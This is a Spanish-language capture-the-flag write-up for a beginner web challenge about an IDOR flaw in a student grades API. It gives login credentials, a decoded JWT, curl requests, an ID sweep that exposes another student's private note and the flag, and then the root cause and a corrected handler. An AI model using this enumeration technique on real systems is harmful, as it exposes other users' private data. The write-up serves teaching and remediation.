# EduLab — Las notas de Manuel

- **Categoría:** Web (Fácil) — 100 pts, 49 solves
- **Autor:** emanuelle
- **Instancia:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{idor_n0tas_privadas_de_manuel}`

## Enunciado (verbatim)

> En el módulo "Mis calificaciones" cada alumno debería ver únicamente sus propias
> notas, pero la pantalla consulta las calificaciones por identificador numérico de
> alumno. Averigua el identificador de otro estudiante (Manuel) y lee la observación
> privada de su examen de Seguridad Operacional.

Credenciales entregadas por el reto:

```
usuario: ana
contraseña: VPJPW5HAYuAUP8uf
```

## Vulnerabilidad

**IDOR (Insecure Direct Object Reference) — autorización a nivel de objeto rota.**

`GET /api/grades/{id}` devuelve el registro de notas de cualquier ID numérico que
venga en la ruta. El handler autentica al llamador (lee la cookie JWT) pero nunca
autoriza el *recurso*: no compara el `id` solicitado con el claim `sub` del token.
Autenticación sí, autorización no.

Ese es todo el bug. Lo demás es enumeración.

## Explotación

### 1. Iniciar sesión y conocer tu propio ID

`POST /api/auth/login` devuelve una cookie de sesión:

```
edulab_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAxIiwidXNlcm5hbWUiOiJhbmEiLCJ1c2VyX2xldmVsIjoiZXN0dWRpYW50ZSJ9...
```

Decodificando el payload del JWT:

```json
{"sub":"1001","username":"ana","user_level":"estudiante"}
```

O sea: **ana = estudiante 1001**. El espacio de IDs es pequeño y secuencial, así
que este solo valor dice por dónde empezar a enumerar.

### 2. Confirmar que el endpoint confía en el parámetro de la ruta

```sh
curl -s -b cookies.txt http://chals.tropicalhunters.com:9015/api/grades/1001
```

```json
{"student":{"id":"1001","name":"Ana (tú)"},
 "grades":[{"studentId":"1001","course":"Navegación Aérea","score":8.5,"note":"Buen avance."},
           {"studentId":"1001","course":"Meteorología","score":7,"note":"Repasar interpretación de METAR."}]}
```

La respuesta se indexa puramente por el segmento de la URL.

### 3. Enumerar IDs vecinos

Barrido de 995–1015:

```
1001 -> {'id': '1001', 'name': 'Ana (tú)'}
1002 -> {'id': '1002', 'name': 'Manuel'}
1003 -> {'id': '1003', 'name': 'Luis'}
others -> {'name': '?'}
```

**Manuel = 1002.**

### 4. Leer la nota privada de Manuel

```sh
curl -s -b cookies.txt http://chals.tropicalhunters.com:9015/api/grades/1002
```

```json
{"student":{"id":"1002","name":"Manuel"},
 "grades":[{"studentId":"1002","course":"Navegación Aérea","score":9.8,"note":"Excelente."},
           {"studentId":"1002","course":"Seguridad Operacional","score":10,
            "note":"Nota privada: TH{idor_n0tas_privadas_de_manuel}"}]}
```

La flag, en el registro de *Seguridad Operacional* tal como predijo el enunciado.

## Causa raíz

El handler es esencialmente así:

```js
// roto
const grades = await db.gradesFor(req.params.id);
return json(grades);
```

La corrección es derivar la identidad del objeto del principal autenticado, nunca
del input del cliente, o verificar que ambos coincidan:

```js
// corregido
const token = verifyCookie(req);
if (token.sub !== req.params.id) return forbidden();
return json(await db.gradesFor(token.sub));
```

Tres aprendizajes generales:

1. **Autenticación ≠ autorización.** Verificar *quién eres* no dice nada sobre
   *qué puedes leer*. Cada lectura a nivel de objeto necesita su propia
   verificación de propiedad.
2. **Nunca tomar el ID del objeto del cliente cuando existe uno autoritativo.**
   El JWT ya trae `sub`; el parámetro de la ruta es redundante y no confiable.
3. **Los IDs numéricos secuenciales hacen el IDOR trivialmente enumerable.**
   Los identificadores opacos (UUID) suben el costo pero no arreglan el defecto —
   lo hace la verificación de autorización.

## Reproducción

```sh
python3 edulab-01-las-notas-de-manuel/solve.py
```

El script inicia sesión, extrae `sub` del JWT, enumera IDs hasta encontrar un
nombre que no sea `?`/el propio, e imprime la flag desde la nota de *Seguridad
Operacional*.

> La instancia es compartida por todas las estaciones y se reinicia cada 30
> minutos, así que IDs y datos generados son temporales. El *espacio* de IDs se
> mantiene estable, por lo que el barrido sigue válido tras un reinicio.
